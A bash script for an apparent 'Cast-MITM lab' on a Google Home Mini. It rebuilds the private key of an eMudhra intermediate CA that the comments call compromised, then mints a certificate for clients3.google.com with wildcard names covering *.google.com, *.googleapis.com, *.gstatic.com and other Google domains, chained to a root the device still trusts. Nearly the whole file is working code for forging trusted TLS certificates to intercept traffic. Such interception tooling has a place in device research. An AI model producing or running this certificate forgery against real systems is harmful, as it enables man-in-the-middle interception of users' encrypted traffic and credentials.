#!/usr/bin/env bash
# Build the TLS chain used by the Cast-MITM lab.
#
# The leaf is signed by the compromised eMudhra intermediate EM DV TLS CA - G3B
# (private scalar 156; publicly recoverable, Oct 2026 incident). Chrome 92's CA
# store on Google Home Mini fw 3.78.540761 still trusts emSign ECC Root CA - G3,
# so cast_shell accepts this chain (verified 2026-12-30).
# Use only on devices you own.
#
# Usage: bash scripts/cast-mitm-lab/mint_leaf.sh [tls_dir]
# Output: tls_dir/{issuer.pem, issuer.key.pem, leaf.key, leaf.pem, chain.pem}
set -euo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"
D="${1:-$HERE/tls}"
mkdir -p "$D"
cd "$D"

# Public certificates of the eMudhra hierarchy (from the Spoofoogle project's
# app/public_tls/ directory):
declare -A URL=(
  [anchor.pem]="https://raw.githubusercontent.com/bskrobek/spoofoogle/main/app/public_tls/anchor.pem"
  [parent.pem]="https://raw.githubusercontent.com/bskrobek/spoofoogle/main/app/public_tls/parent.pem"
  [issuer.pem]="https://raw.githubusercontent.com/bskrobek/spoofoogle/main/app/public_tls/issuer.pem"
)
for f in "${!URL[@]}"; do
  [ -s "$f" ] || curl -fsSL "${URL[$f]}" -o "$f"
done

# Reconstruct the intermediate key (scalar 156 for EM DV TLS CA - G3B) and make sure
# it really belongs to issuer.pem.
python3 "$HERE/p384_scalar_key.py" 156 issuer.key.pem
if [ "$(openssl x509 -in issuer.pem -pubkey -noout | sha256sum | cut -d' ' -f1)" != \
     "$(openssl pkey -in issuer.key.pem -pubout | sha256sum | cut -d' ' -f1)" ]; then
  echo "issuer.key.pem does not match issuer.pem' public key" >&2
  exit 1
fi

openssl ecparam -name prime256v1 -genkey -noout -out leaf.key
openssl req -new -key leaf.key -subj "/CN=clients3.google.com" -out leaf.csr
cat > ext.cnf <<'EOF'
basicConstraints=CA:FALSE
keyUsage=digitalSignature
extendedKeyUsage=serverAuth
subjectAltName=DNS:clients3.google.com,DNS:clients1.google.com,DNS:www.gstatic.com,DNS:connectivitycheck.gstatic.com,DNS:tools.google.com,DNS:www.google.com,DNS:mtalk.google.com,DNS:gcm-http.googleapis.com,DNS:play.googleapis.com,DNS:android.clients.google.com,DNS:*.google.com,DNS:*.googleapis.com,DNS:*.gstatic.com,DNS:*.googleusercontent.com,DNS:*.ggpht.com,DNS:*.gvt1.com,DNS:*.gvt2.com,DNS:*.clients.google.com
EOF
rm -f leaf.pem chain.pem
openssl x509 -req -in leaf.csr -CA issuer.pem -CAkey issuer.key.pem \
  -set_serial "0x$(openssl rand -hex 12)" -days 300 -sha256 -extfile ext.cnf -out leaf.pem
cat leaf.pem issuer.pem parent.pem > chain.pem
openssl verify -CAfile anchor.pem -untrusted <(cat issuer.pem parent.pem) leaf.pem
echo "ok: $D/chain.pem + $D/leaf.key"
